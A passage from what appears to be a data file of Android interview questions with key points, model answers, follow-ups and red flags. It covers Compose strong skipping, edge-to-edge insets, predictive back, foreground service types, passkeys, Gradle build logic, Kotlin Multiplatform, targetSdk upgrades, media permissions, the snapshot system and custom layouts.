- **What stability still buys**: identity comparison only helps if the caller passes the *same instance*. A list rebuilt during composition (\`items.filter { ... }\`) or a fresh model mapped on every emission is a new object each time, so the child still re-runs. Making the type stable (immutable collections, \`@Immutable\`, stability config file) lets \`equals\` skip equal-but-new instances.
- **The trap it makes visible**: mutating an unstable object in place and passing the same reference means \`===\` is true and the child is **skipped** — the UI shows stale data. Expose new immutable instances, or hold the data in snapshot state.
- **Escape hatches**: \`@NonSkippableComposable\` opts one function out; \`@DontMemoize\` opts one lambda out of auto-remembering; the feature flag in the \`composeCompiler { featureFlags }\` block disables it module-wide.

\`\`\`kotlin
@Composable fun Cart(items: List<Item>, onRemove: (Item) -> Unit) { /* ... */ }

// Parent recomposes for an unrelated reason:
Cart(items = state.items, onRemove = { vm.remove(it) })
// strong skipping: same 'items' instance -> ===, lambda auto-remembered -> Cart skips
Cart(items = state.items.filter { it.inStock }, onRemove = { vm.remove(it) })
// new list instance each time -> Cart re-runs (stable type + equals would skip)
\`\`\``,
    answer: `- Since the Kotlin 2.0.20 Compose compiler, every restartable composable is skippable: unstable params compare by identity, stable ones by \`equals\`
- Lambdas inside composables are auto-remembered by their captures, so manual \`remember\` around lambdas is mostly unnecessary
- Stability still matters for values re-created each composition, and in-place mutation now silently skips updates`,
    followUp: `**Follow-up:** Does strong skipping mean you can stop caring about \`@Immutable\` and immutable collections?
> No. It removes the "one unstable param disables skipping" cliff, but identity only matches when the same instance is passed. Anything mapped or filtered during composition is new every time; a stable type with \`equals\` is what lets those skip.

**Asked as: What is Compose strong skipping mode (default since Kotlin 2.0.20), and what changes about stability and lambdas?**`,
    redFlags: `- Still claims "an unstable \`List\` parameter makes a composable non-skippable" for a Kotlin 2.0.20+ project
- Mutates a list in place and passes the same reference, expecting the child to update
- Wraps every lambda in \`remember\` without knowing the compiler already memoizes it`,
  },
  {
    id: 'tech-199',
    type: 'technical',
    num: 199,
    difficulty: 'M',
    star: true,
    section: 'Android Core',
    title: 'How do you handle edge-to-edge and window insets on SDK 35?',
    tags: [ 'edge-to-edge', 'insets', 'compose', 'targetsdk', 'android-15', 'ui' ],
    related: [ 'tech-64', 'tech-200', 'tech-205', 'tech-104' ],
    keyPoints: `- **The change**: on Android 15+, an app targeting SDK 35 is drawn edge-to-edge by default — content goes behind the status bar, navigation bar and display cutout. \`window.statusBarColor\` / \`navigationBarColor\` are deprecated and have no effect; the gesture bar is transparent and 3-button navigation gets a translucent scrim.
- **What breaks**: toolbars under the status bar, bottom buttons hidden behind the navigation bar, the last list item unreachable, text fields covered by the IME, and content under a camera cutout in landscape.
- **Opt-out is temporary**: the \`windowOptOutEdgeToEdgeEnforcement\` theme attribute only buys time — it is deprecated and ignored once you target SDK 36. Treat insets as required work.
- **Backward-consistent setup**: call \`enableEdgeToEdge()\` (androidx.activity) in \`onCreate\` so older Android versions behave the same; it also picks system-bar icon contrast for you.
- **Compose**:
  - \`Scaffold\` passes \`innerPadding\`; apply it to content. Material 3 \`TopAppBar\`, \`NavigationBar\` and \`ModalBottomSheet\` handle their own insets
  - outside a \`Scaffold\`, use \`Modifier.safeDrawingPadding()\` / \`windowInsetsPadding(WindowInsets.safeDrawing)\` (system bars + cutout + IME), or narrower sets like \`systemBars\` / \`navigationBars\`
  - \`imePadding()\` for forms; the inset modifiers consume what they apply, so nested padding is not applied twice
  - lists: pass the insets as \`contentPadding\` so items scroll *under* the bar but the last item can still scroll clear of it
- **Views**: \`ViewCompat.setOnApplyWindowInsetsListener\` reading \`WindowInsetsCompat.Type.systemBars()\` / \`displayCutout()\` / \`ime()\`, then \`updatePadding\` or margins; for a \`RecyclerView\` use padding plus \`clipToPadding="false"\`.

\`\`\`kotlin
override fun onCreate(savedInstanceState: Bundle?) {
    enableEdgeToEdge()
    super.onCreate(savedInstanceState)
    setContent {
        Scaffold(topBar = { TopAppBar(title = { Text("Feed") }) }) { inner ->
            LazyColumn(contentPadding = inner) { /* items */ }
        }
    }
}
\`\`\``,
    answer: `- Targeting SDK 35 on Android 15+ draws the app behind system bars and cutouts; bar-color APIs stop working, and the opt-out is ignored from SDK 36
- Call \`enableEdgeToEdge()\` and handle insets deliberately: \`Scaffold\` \`innerPadding\`, \`safeDrawingPadding()\`, \`imePadding()\`, or \`setOnApplyWindowInsetsListener\` in Views
- Lists take insets as \`contentPadding\` so content scrolls under the bar but stays reachable`,
    followUp: `**Follow-up:** Why apply the navigation-bar inset as \`contentPadding\` on a \`LazyColumn\` instead of padding the list itself?
> Padding the list shrinks its viewport, so content stops above the bar and the edge-to-edge look is lost. \`contentPadding\` keeps the viewport full-height (items scroll behind the translucent bar) while letting the last item scroll fully into view.

**Follow-up:** What breaks once an app targeting SDK 35 enforces edge-to-edge, and how do you apply window insets correctly?`,
    redFlags: `- Ships the \`windowOptOutEdgeToEdgeEnforcement\` opt-out as the fix
- Hard-codes a 24dp status-bar height instead of reading insets
- Pads both a parent and a child with the same insets, doubling the gap`,
  },
  {
    id: 'tech-200',
    type: 'technical',
    num: 200,
    difficulty: 'M',
    star: false,
    section: 'Android Core',
    title: 'What is predictive back, and how do you migrate back handling from `onBackPressed()` to it?',
    tags: [ 'predictive-back', 'navigation', 'back', 'compose', 'targetsdk' ],
    related: [ 'tech-28', 'tech-151', 'tech-199', 'tech-205' ],
    keyPoints: `- **What it is**: during the back swipe the system shows a preview of where back leads (home, the previous activity or task, or an in-app animation driven by the gesture), and the user can still cancel. It started as an opt-in in Android 13 via \`android:enableOnBackInvokedCallback="true"\`; from Android 15 the system animations are shown to opted-in apps without a developer option.
- **Why the API had to change**: to animate *before* the gesture commits, the system must know **ahead of time** whether your app will consume back. \`onBackPressed()\` and \`KEYCODE_BACK\` decide only at the end, so they cannot drive a preview.
- **Android 16 / targetSdk 36**: predictive back is on by default for apps targeting it — \`onBackPressed()\` is no longer called and \`KEYCODE_BACK\` is not dispatched. Unmigrated back logic simply stops running.
- **The model**: register \`OnBackPressedCallback\`s on \`onBackPressedDispatcher\` and keep \`isEnabled\` in sync with state (e.g. enabled only while a bottom sheet is open). When no callback is enabled, the system handles back and can play the back-to-home or cross-activity animation.
- **Progress callbacks**: \`handleOnBackStarted\`, \`handleOnBackProgressed(BackEventCompat)\` (progress 0..1, swipe edge), \`handleOnBackPressed\` (commit) and \`handleOnBackCancelled\` let you drive a custom in-app animation.
- **Compose**: \`BackHandler(enabled = sheetOpen) { close() }\`; for gesture-driven animation \`PredictiveBackHandler\` gives a \`Flow<BackEventCompat>\` — collect progress, commit after the flow completes, and treat \`CancellationException\` as a cancelled gesture. Recent Fragment, Navigation and Material components animate predictive back for you.

\`\`\`kotlin
PredictiveBackHandler(enabled = drawerOpen) { progress ->
    try {
        progress.collect { e -> drawerOffset = e.progress }
        closeDrawer()                    // gesture committed
    } catch (e: CancellationException) {
        drawerOffset = 0f                // gesture cancelled
        throw e
    }
}
\`\`\``,
    answer: `- The system previews the back destination during the gesture, so it must know in advance whether the app handles back
- Replace \`onBackPressed()\`/\`KEYCODE_BACK\` with \`OnBackPressedCallback\`s whose \`isEnabled\` tracks state; \`BackHandler\`/\`PredictiveBackHandler\` in Compose
- Targeting Android 16 turns it on by default: \`onBackPressed()\` is no longer called, so unmigrated logic silently stops`,
    followUp: `**Follow-up:** Why is an always-enabled callback that decides inside \`handleOnBackPressed\` an anti-pattern?
> The system sees an enabled callback and assumes the app consumes back, so it cannot play back-to-home or cross-activity previews, and toggling \`isEnabled = false\` then re-dispatching from inside it is a hack. Keep \`isEnabled\` true only while the app really intercepts back.`,
    redFlags: `- Still overrides \`onBackPressed()\` in new code
- Leaves one callback permanently enabled and decides at back-time
- Has not checked what happens to existing back logic when targeting SDK 36`,
  },
  {
    id: 'tech-201',
    type: 'technical',
    num: 201,
    difficulty: 'M',
    star: true,
    section: 'Android Core',
    title: 'When must you use a foreground service, and which type?',
    tags: [ 'foreground-service', 'services', 'background-work', 'android-14', 'android-15', 'targetsdk' ],
    related: [ 'tech-30', 'tech-32', 'tech-31', 'tech-205' ],
    keyPoints: `- **Requirement (targetSdk 34+)**: every foreground service declares at least one \`android:foregroundServiceType\` in the manifest and passes matching types to \`startForeground()\`. Missing type → \`MissingForegroundServiceTypeException\`.
- **Per-type permissions**: each type has its own normal permission (\`FOREGROUND_SERVICE_LOCATION\`, \`FOREGROUND_SERVICE_DATA_SYNC\`, …) on top of \`FOREGROUND_SERVICE\`, and some need runtime prerequisites at start time — \`location\` needs a granted location permission, \`camera\`/\`microphone\` need those permissions. Missing ones throw \`SecurityException\`.
- **Types**: \`camera\`, \`connectedDevice\`, \`dataSync\`, \`health\`, \`location\`, \`mediaPlayback\`, \`mediaProjection\`, \`microphone\`, \`phoneCall\`, \`remoteMessaging\`, \`shortService\`, \`specialUse\`, \`systemExempted\` (plus \`mediaProcessing\` from Android 15). \`specialUse\` needs a manifest property explaining the use case and is reviewed by Play.
- **\`shortService\`**: no extra permission, but a hard limit of about 3 minutes; the system calls \`onTimeout()\` and the service must stop promptly or the app gets an ANR.
- **Android 15 limits**: \`dataSync\` (and \`mediaProcessing\`) get a 6-hour budget per 24 hours, signalled through \`onTimeout(startId, fgsType)\`; several types can no longer be started from a \`BOOT_COMPLETED\` receiver.
- **Play policy**: apps targeting 34+ declare their foreground service types and justification in Play Console.
- **Background start**: since Android 12 a foreground service generally cannot be started while the app is in the background (\`ForegroundServiceStartNotAllowedException\`), outside listed exemptions.
- **Often the right answer is not a service**: deferrable or retryable work → WorkManager (expedited for short urgent work, \`setForeground\` with a type for long work); a user-initiated download/upload → a user-initiated data transfer job (Android 14+); media playback → \`MediaSessionService\`.

\`\`\`kotlin
// <service android:name=".TrackingService" android:foregroundServiceType="location" />
// <uses-permission android:name="android.permission.FOREGROUND_SERVICE_LOCATION" />
ServiceCompat.startForeground(
    this, NOTIF_ID, notification,
    ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION,
)
\`\`\``,
    answer: `- Targeting SDK 34+, each foreground service declares a \`foregroundServiceType\`, its \`FOREGROUND_SERVICE_<TYPE>\` permission and runtime prerequisites, and passes the type to \`startForeground\`
- \`shortService\` is time-limited (~3 min); Android 15 caps \`dataSync\` at 6h per day and blocks several types from \`BOOT_COMPLETED\`
- Prefer WorkManager or user-initiated data transfer jobs; a foreground service is for ongoing, user-visible work`,
    followUp: `**Follow-up:** A sync service used to run as an untyped foreground service. What do you migrate it to?
> If it is deferrable, a WorkManager worker with constraints. If the user started a large transfer, a user-initiated data transfer job. Only if it must run continuously and visibly does it stay a \`dataSync\` foreground service — and then it must handle the Android 15 timeout.

**Asked as: Foreground service types: what does Android 14+ require, and when should work not be a foreground service at all?**`,
    redFlags: `- Declares \`specialUse\` or several types "just in case"
- Starts a foreground service from the background and is surprised by \`ForegroundServiceStartNotAllowedException\`
- Uses a foreground service for work WorkManager would schedule more cheaply`,
  },
  {
    id: 'tech-202',
    type: 'technical',
    num: 202,
    difficulty: 'M',
    star: true,
    section: 'Performance & Security',
    title: 'How do passkeys work, and how do you implement sign-in with Credential Manager on Android?',
    tags: [ 'security', 'authentication', 'passkeys', 'credential-manager', 'fido2' ],
    related: [ 'tech-166', 'tech-58', 'tech-37', 'tech-62' ],
    keyPoints: `- **Credential Manager** (\`androidx.credentials\`) is the Jetpack API that unifies passwords, **passkeys** and federated sign-in (Sign in with Google via the \`googleid\` library) behind one bottom-sheet UI. It replaces Smart Lock for Passwords, One Tap and the legacy Google Sign-In APIs.
- **Passkeys** are FIDO2/WebAuthn credentials: the device (or a password manager such as Google Password Manager, which syncs them end-to-end encrypted) keeps a private key; the server stores only the **public key**. Sign-in is the device signing a server challenge after a local unlock (biometric/PIN).
- **Why they beat passwords**: nothing reusable is stored server-side or typed by the user, and each passkey is bound to the relying party's domain, so a phishing site cannot obtain a valid assertion.
- **Registration**: server returns WebAuthn creation options (challenge, RP id, user id) as JSON → \`CreatePublicKeyCredentialRequest(json)\` → \`credentialManager.createCredential(activity, request)\` → send \`registrationResponseJson\` back for the server to verify and store.
- **Sign-in**: one \`GetCredentialRequest\` with \`GetPublicKeyCredentialOption(json)\` and \`GetPasswordOption()\` (and optionally a Google ID option) → the result is a \`PublicKeyCredential\` (send \`authenticationResponseJson\` to verify) or a \`PasswordCredential\`.
- **App ↔ domain association**: the RP domain's Digital Asset Links file (\`/.well-known/assetlinks.json\`) must list the app's package and signing-cert fingerprint, or the platform refuses to use passkeys for that RP. The server checks the Android origin (\`android:apk-key-hash:...\`) alongside web origins.
- **Errors and UX**: \`NoCredentialException\` → offer sign-up; \`GetCredentialCancellationException\` → user dismissed, do not nag. Passkeys need Android 9+; on older devices the same call still returns passwords.
- The challenge must be single-use and verified server-side — the client never decides that a sign-in succeeded.

\`\`\`kotlin
suspend fun signIn(activity: Activity, requestJson: String) {
    val request = GetCredentialRequest(listOf(
        GetPublicKeyCredentialOption(requestJson),
        GetPasswordOption(),
    ))
    try {
        when (val cred = CredentialManager.create(activity).getCredential(activity, request).credential) {
            is PublicKeyCredential -> api.verifyPasskey(cred.authenticationResponseJson)
            is PasswordCredential -> api.login(cred.id, cred.password)
        }
    } catch (e: NoCredentialException) { showSignUp() }
}
\`\`\``,
    answer: `- A passkey is a FIDO2 key pair: the private key stays on the device or password manager, the server keeps the public key and verifies a signed challenge — phishing-resistant because it is bound to the domain
- Credential Manager (\`androidx.credentials\`) offers passkeys, passwords and Sign in with Google from one \`getCredential\`/\`createCredential\` call
- It needs Digital Asset Links between app and domain, and every challenge is verified server-side`,
    followUp: `**Follow-up:** How is a passkey different from biometric authentication with the Keystore?
> Biometric + Keystore protects a key or token that only your app on that device can use, and the server still has to trust some earlier credential. A passkey is the account credential itself: a standard WebAuthn key pair the server registered, usable across devices through the password manager and on the web. The biometric is only the local unlock in both cases.`,
    redFlags: `- Thinks a passkey sends a fingerprint or biometric to the server
- Verifies the assertion on the client instead of the server
- Forgets \`assetlinks.json\`, so passkeys fail only in the real app`,
  },
  {
    id: 'tech-203',
    type: 'technical',
    num: 203,
    difficulty: 'H',
    star: false,
    section: 'Engineering',
    title: 'How do you structure Gradle build logic for a large app?',
    tags: [ 'gradle', 'build', 'convention-plugins', 'modularization', 'configuration-cache', 'version-catalogs', 'multi-module' ],
    related: [ 'tech-60', 'tech-106', 'tech-102', 'tech-197' ],
    keyPoints: `- **Problem**: with 50+ modules, copy-pasted \`android { }\` blocks drift (different \`compileSdk\`, Java target, lint settings), and a cross-cutting change means editing every module.
- **Convention plugins**: precompiled plugins such as \`myapp.android.library\`, \`myapp.android.feature\`, \`myapp.compose\` live in an **included build** (\`build-logic/\` wired with \`pluginManagement { includeBuild("build-logic") }\`). Each module's script shrinks to a \`plugins { }\` block plus its own dependencies.
- **Why \`build-logic\` over \`buildSrc\`**: both work, but any change in \`buildSrc\` invalidates the whole build's script classpath. An included build is an ordinary Gradle build — it composes with other builds, can be split into several plugins, and is the layout Google's Now in Android sample uses.
- **Version catalog** (\`gradle/libs.versions.toml\`) holds coordinates and versions; convention plugins read it too, so versions live in one place (tech-106).
- **Module graph**: \`:app\` → \`:feature:*\` → \`:core:*\` (data, domain, designsystem, testing). Features never depend on each other; navigation contracts go in a small \`api\` module. A change in a leaf rebuilds only its dependents, and \`implementation\` (not \`api\`) keeps the recompile set small.
- **Configuration-cache safety** (stable since Gradle 8.1): the configuration phase is cached only if build logic avoids reading \`project\` at execution time, \`allprojects { }\`/\`subprojects { }\` cross-configuration, \`afterEvaluate\` hacks and eager \`tasks.create\`. Use \`tasks.register\`, the \`Provider\` API, and plugins applied per module.
- **Android-specific**: non-transitive R classes (default since AGP 8.0) keep each module's R class small; KSP over kapt.
- **Measure**: build scans and \`--profile\` show configuration time vs execution time and cache hit rates before and after restructuring.

\`\`\`kotlin
// build-logic/convention/src/main/kotlin/AndroidLibraryConventionPlugin.kt
class AndroidLibraryConventionPlugin : Plugin<Project> {
    override fun apply(target: Project) = with(target) {
        pluginManager.apply("com.android.library")
        pluginManager.apply("org.jetbrains.kotlin.android")
        extensions.configure<LibraryExtension> {
            compileSdk = 35
            defaultConfig.minSdk = 24
        }
    }
}
// feature/cart/build.gradle.kts
plugins { id("myapp.android.feature") }
\`\`\``,
    answer: `- Shared configuration goes into convention plugins in an included \`build-logic\` build; each module only applies plugins and declares its own dependencies
- Versions live in one version catalog; the module graph is app → feature → core, with no feature-to-feature edges
- Keep scripts configuration-cache safe: no \`allprojects\`/\`afterEvaluate\` cross-configuration, lazy \`tasks.register\` and Providers`,
    followUp: `**Follow-up:** Why do \`subprojects { }\` blocks in the root script hurt large builds?
> They couple every module's configuration to the root script, force eager configuration of every project, and conflict with configuration caching and project isolation. Convention plugins applied explicitly by each module give the same reuse without the coupling.

**Asked as: How do you structure Gradle build logic for a large multi-module app — convention plugins in \`build-logic\`, version catalogs, and configuration-cache-safe scripts?**`,
    redFlags: `- Puts version strings and shared \`android { }\` config in the root \`build.gradle\` via \`subprojects { }\`
- Lets feature modules depend directly on each other
- Restructures modules without measuring configuration vs execution time first`,
  },
  {
    id: 'tech-204',
    type: 'technical',
    num: 204,
    difficulty: 'H',
    star: true,
    section: 'Architecture',
    title: 'What would you share with Kotlin Multiplatform, and at what cost?',
    tags: [ 'kmp', 'kotlin-multiplatform', 'ios', 'architecture', 'code-sharing' ],
    related: [ 'tech-45', 'tech-102', 'tech-197', 'tech-74', 'tech-132' ],
    keyPoints: `- **Status**: Kotlin Multiplatform has been stable since Kotlin 1.9.20, and Google supports it for sharing business logic; several Jetpack libraries publish KMP artifacts (e.g. Room, DataStore, Lifecycle/ViewModel, Collection).
- **Structure**: one Gradle module with source sets — \`commonMain\` (pure Kotlin), \`androidMain\`, \`iosMain\` — compiled to JVM bytecode for Android and to a native framework via Kotlin/Native for iOS.
- **Typical shared layer**: networking (Ktor), serialization (kotlinx.serialization), persistence (Room KMP or SQLDelight), repositories, validation, domain rules, and often presentation state (ViewModels exposing \`StateFlow\`). UI stays native (Compose + SwiftUI) or moves to Compose Multiplatform — a separate, team-level decision.
- **Platform APIs**: prefer an interface in \`commonMain\` with platform implementations injected via DI. \`expect\`/\`actual\` suits small functions and values; \`expect\`/\`actual\` classes are still Beta.
- **iOS interop is the real cost**:
  - Swift sees an Objective-C-shaped API: \`suspend\` functions become completion handlers (callable with Swift \`async\`), \`Flow\` needs a wrapper, sealed classes are not exhaustive in a Swift \`switch\`, and generics on interfaces are lost
  - tools such as SKIE or KMP-NativeCoroutines smooth this; direct Swift export is still experimental
  - iOS engineers need to read, debug and review Kotlin, and build times for the iOS framework are longer
- **Adoption path**: start with one well-tested, non-UI module (e.g. a pricing or sync engine) shipped as an XCFramework via Swift Package Manager or CocoaPods, measure, then widen.

\`\`\`kotlin
// commonMain
interface SecureStore { fun put(key: String, value: String) }
class SessionRepository(private val api: AuthApi, private val store: SecureStore) {
    suspend fun login(user: String, pass: String) = api.login(user, pass).also { store.put("token", it.token) }
}
// androidMain: class KeystoreSecureStore(...) : SecureStore
// iosMain:     class KeychainSecureStore(...) : SecureStore
\`\`\``,
    answer: `- Share non-UI logic in \`commonMain\` (networking, persistence, repositories, domain, often ViewModels); keep UI native unless the team chooses Compose Multiplatform
- Reach platform APIs through interfaces injected per platform, using \`expect\`/\`actual\` only for small pieces
- The main cost is iOS interop (Objective-C-shaped API, Flow/suspend wrappers) and iOS engineers owning Kotlin — start with one module`,
    followUp: `**Follow-up:** Why share logic but not UI on a mature app with separate Android and iOS teams?
> Business rules and data handling are where the two apps silently diverge and where bugs are duplicated; UI is where each platform's conventions and existing code are strongest. Sharing logic gets most of the consistency win at lower migration risk, and Compose Multiplatform can be evaluated later per screen.

**Asked as: How would you use Kotlin Multiplatform to share logic between Android and iOS — what do you share, and what are the real costs?**`,
    redFlags: `- Pitches KMP as "write once, ship UI everywhere" without discussing the iOS team
- Exposes raw \`Flow\` or sealed hierarchies to Swift and ignores the interop shape
- Uses \`expect\`/\`actual\` classes for everything instead of interfaces and DI`,
  },
  {
    id: 'tech-205',
    type: 'technical',
    num: 205,
    difficulty: 'M',
    star: true,
    section: 'Engineering',
    title: 'How do you plan a `targetSdk` upgrade (e.g. 34 → 35 → 36) without breaking production?',
    tags: [ 'targetsdk', 'compatibility', 'release', 'play-store', 'android-15', 'android-16' ],
    related: [ 'tech-199', 'tech-200', 'tech-201', 'tech-105' ],
    keyPoints: `- **The three numbers**: \`compileSdk\` is which APIs you can call; \`minSdk\` is the oldest device you install on; \`targetSdk\` is which **behaviour changes** you have opted into. Raising \`targetSdk\` changes runtime behaviour on new devices, not on old ones.
- **Why you cannot skip it**: Google Play requires new apps and updates to target an API level within about a year of the latest Android release, with a deadline each August; falling behind blocks releases.
- **Process**:
  1. Bump \`compileSdk\` first and fix deprecations/lint while behaviour is unchanged
  2. Read the "behaviour changes: apps targeting X" list (separate from the "all apps" list, which already applies)
  3. Upgrade AndroidX/AGP/libraries that already handle the change
  4. Test each change in isolation with the compatibility framework (Developer options → App Compatibility Changes, or \`adb shell am compat enable <CHANGE> <package>\`)
  5. Bump \`targetSdk\`, run the full test matrix on the newest OS, then a staged rollout watching crash and ANR rates
- **Recent examples worth knowing**:
  - 34 (Android 14): foreground service types required (tech-201); runtime-registered receivers must declare exported or not
  - 35 (Android 15): edge-to-edge enforced (tech-199); \`dataSync\` foreground service timeout
  - 36 (Android 16): edge-to-edge opt-out ignored; predictive back on by default, so \`onBackPressed()\` is no longer called (tech-200); orientation, resizability and aspect-ratio restrictions ignored on large screens (≥ 600dp)
- **Ownership**: a tracking issue per behaviour change with an owner and a test, because these regressions land on the newest OS first and often only on certain form factors.`,
    answer: `- \`targetSdk\` opts you into behaviour changes; Play forces a yearly bump, so plan it rather than react
- Bump \`compileSdk\` first, read the "apps targeting X" changes, upgrade libraries, test each change with the compatibility framework
- Then raise \`targetSdk\`, test on the newest OS and large screens, and ship with a staged rollout`,
    followUp: `**Follow-up:** What is the difference between raising \`compileSdk\` and raising \`targetSdk\`?
> \`compileSdk\` only changes which APIs and lint checks you build against — runtime behaviour is untouched. \`targetSdk\` tells the OS which compatibility behaviours to drop for your app, so it is the one that can break things on users' devices.`,
    redFlags: `- Confuses \`targetSdk\` with \`minSdk\` or \`compileSdk\`
- Bumps \`targetSdk\` the week of the Play deadline with no testing on the newest OS
- Reads only the "all apps" behaviour changes and misses the targeted ones`,
  },
  {
    id: 'tech-206',
    type: 'technical',
    num: 206,
    difficulty: 'M',
    star: false,
    section: 'Android Core',
    title: 'How have media and notification permissions changed since Android 13?',
    tags: [ 'permissions', 'photo-picker', 'notifications', 'privacy', 'android-13', 'android-14' ],
    related: [ 'tech-37', 'tech-205', 'tech-82', 'tech-201' ],
    keyPoints: `- **Request flow (all versions)**: \`ActivityResultContracts.RequestPermission\` / \`RequestMultiplePermissions\`; ask in context, at the moment the feature needs it; show rationale when \`shouldShowRequestPermissionRationale()\` is true; after repeated denial the system stops prompting, so offer a path to app settings and keep the app usable.
- **Android 13 (targetSdk 33)**:
  - \`READ_EXTERNAL_STORAGE\` no longer grants media; use granular \`READ_MEDIA_IMAGES\`, \`READ_MEDIA_VIDEO\`, \`READ_MEDIA_AUDIO\`
  - **\`POST_NOTIFICATIONS\`** is a runtime permission — an app targeting 33+ must request it before it can post (non-exempt) notifications, so time the request to when notifications are clearly valuable
- **Android 14 — partial media access**: the user can grant access to *selected* photos/videos only. Declare \`READ_MEDIA_VISUAL_USER_SELECTED\` to handle it properly (re-query what is accessible on every return to the screen and offer "select more"); without it, the app gets temporary access to the chosen items.
- **Photo Picker**: \`ActivityResultContracts.PickVisualMedia()\` / \`PickMultipleVisualMedia(n)\` needs **no permission**; the user chooses items and the app gets URIs to those only. It is backported to older Android versions through Google Play services. Play policy expects apps whose core function is not photo/video management to use the picker rather than broad media permissions.
- **Location for comparison**: approximate vs precise (Android 12), and background location requested separately from foreground (Android 11) — the same "minimum access, in context" pattern.

\`\`\`kotlin
val pickPhoto = registerForActivityResult(ActivityResultContracts.PickVisualMedia()) { uri ->
    uri?.let(viewModel::onPhotoPicked)
}
pickPhoto.launch(PickVisualMediaRequest(ActivityResultContracts.PickVisualMedia.ImageOnly))
\`\`\``,
    answer: `- Android 13 split media access into \`READ_MEDIA_*\` and made \`POST_NOTIFICATIONS\` a runtime permission; Android 14 lets users grant only selected photos
- For "pick a photo" use the Photo Picker — no permission at all, and Play expects it unless media is the app's core function
- Ask in context with rationale, handle partial and denied grants, and keep the app usable without them`,
    followUp: `**Follow-up:** A user granted "selected photos" on Android 14 and later wants to add more. How does your gallery screen handle it?
> Declare \`READ_MEDIA_VISUAL_USER_SELECTED\`, re-query MediaStore whenever the screen resumes (the accessible set can change), and show a "manage selection" action that requests the permission again so the system re-opens the selection UI.`,
    redFlags: `- Requests \`READ_MEDIA_IMAGES\` just to let the user pick an avatar
- Requests notification permission on first launch with no context
- Assumes a granted media permission means access to the full library on Android 14+`,
  },
  {
    id: 'tech-207',
    type: 'technical',
    num: 207,
    difficulty: 'M',
    star: true,
    section: 'Jetpack',
    title: 'How does the Compose snapshot system work?',
    tags: [ 'compose', 'state', 'snapshot', 'snapshotflow', 'concurrency' ],
    related: [ 'tech-108', 'tech-120', 'tech-13', 'tech-136' ],
    keyPoints: `- **What it is**: every \`MutableState\` (\`mutableStateOf\`, \`mutableStateListOf\`, \`mutableStateMapOf\`) stores its value in snapshot-aware records. A **snapshot** is an isolated, consistent view of all state objects — roughly MVCC for in-memory state. There is always a **global snapshot**; code outside any explicit snapshot reads and writes that one.
- **Read tracking**: while a composable (or layout/draw block) runs, Compose installs a **read observer**. Every \`state.value\` read registers "this scope depends on this state". That is why reading state in a lambda passed down (deferred read) moves invalidation to a smaller scope.
- **Write notification**: writes are collected and announced through **apply observers** (\`Snapshot.registerApplyObserver\`). The Recomposer listens, maps the changed states to the scopes that read them, and schedules recomposition for the next frame. Global-snapshot writes are batched and sent with \`Snapshot.sendApplyNotifications()\`, which Compose triggers for you.
- **Mutable snapshots**: \`Snapshot.withMutableSnapshot { a.value = 1; b.value = 2 }\` makes several writes atomic — readers see none or all of them. Composition itself runs inside a mutable snapshot and applies it at the end, which is how Compose can run composition off the main thread in principle.
- **Write conflicts**: if two snapshots change the same state, \`apply()\` asks the state's \`SnapshotMutationPolicy.merge\`; without a merge the later apply returns \`SnapshotApplyResult.Failure\`. Policies: \`structuralEqualityPolicy()\` (default — equal values are not a change), \`referentialEqualityPolicy()\`, \`neverEqualPolicy()\` (every write is a change).
- **\`snapshotFlow { }\`**: turns state reads into a cold \`Flow\`. It runs the block, records the states read, and re-runs it whenever one of them changes, emitting only when the result differs from the previous one. Use it to bridge Compose state into coroutine logic (analytics on scroll position, saving a text field).
- **Thread safety**: writing \`MutableState\` from a background thread is allowed (it goes into the global snapshot), but compound updates should use \`withMutableSnapshot\` or move to the ViewModel's \`StateFlow\`.
- **Pitfalls**: a plain \`ArrayList\` inside \`mutableStateOf\` is not observed when mutated — use \`mutableStateListOf\` or replace the list. Writing state that the same composition just read (a backwards write) triggers endless recomposition.

\`\`\`kotlin
@Composable
fun ArticleList(listState: LazyListState, onSeen: (Int) -> Unit) {
    LaunchedEffect(listState) {
        snapshotFlow { listState.firstVisibleItemIndex } // re-reads on each scroll change
            .distinctUntilChanged()
            .collect { onSeen(it) }                       // ordinary coroutine code
    }
}

// Two fields updated atomically: no frame can observe one without the other
Snapshot.withMutableSnapshot {
    firstName.value = "Ada"
    lastName.value = "Lovelace"
}
\`\`\``,
    answer: `- Compose state lives in snapshots, isolated consistent views like MVCC; composition records which state it reads, and apply observers turn writes into recomposition of exactly those scopes
- \`withMutableSnapshot\` makes multi-state writes atomic; conflicting applies are resolved by the state's \`SnapshotMutationPolicy\` or fail
- \`snapshotFlow\` converts state reads into a cold Flow that emits when the read value changes`,
    followUp: `**Follow-up:** Why does mutating a list held in \`mutableStateOf(ArrayList())\` not update the UI?
> The state object holds a reference, and \`add()\` never writes to the state, so no apply notification fires. Use \`mutableStateListOf\` (a snapshot-aware list) or write a new immutable list to the state.`,
    redFlags: `- Thinks Compose diffs the UI tree to find changes instead of tracking state reads
- Mutates a plain collection inside state and expects recomposition
- Collects \`snapshotFlow\` outside a lifecycle-bound scope such as \`LaunchedEffect\``,
  },
  {
    id: 'tech-208',
    type: 'technical',
    num: 208,
    difficulty: 'H',
    star: false,
    section: 'Jetpack',
    title: 'How do custom layouts work in Compose?',
    tags: [ 'compose', 'layout', 'custom-layout', 'subcomposelayout', 'performance' ],
    related: [ 'tech-44', 'tech-94', 'tech-108', 'tech-120' ],
    keyPoints: `- **Three phases**: composition (what to show) → layout (measure and place) → drawing. A custom layout lives in the layout phase, so state read only inside the placement block re-runs layout, not composition.
- **\`Layout\`**: receives \`measurables\` (one per child) and \`constraints\` from the parent. Measure each child with constraints to get a \`Placeable\`, then call \`layout(width, height) { placeable.placeRelative(x, y) }\` to set your size and positions. \`placeRelative\` mirrors for RTL; \`place\` does not.
- **Constraints flow down, sizes flow up**: \`Constraints\` carry min/max width and height. Loosen them for children with \`constraints.copy(minWidth = 0, minHeight = 0)\`, and keep your own size inside the incoming constraints with \`constrainWidth\`/\`constrainHeight\`.
- **Single-pass measurement**: each child may be measured **once** per layout pass — measuring twice throws. That rule keeps deep nesting linear, unlike the View system's repeated measure passes. When a parent needs information first, use **intrinsics** (\`IntrinsicSize.Min/Max\`, \`minIntrinsicWidth\`), which query sizes without measuring.
- **\`Modifier.layout { }\`**: the smaller tool, for changing how one element is measured or placed (offsets, a custom baseline padding). Reach for \`Layout\` when you arrange several children.
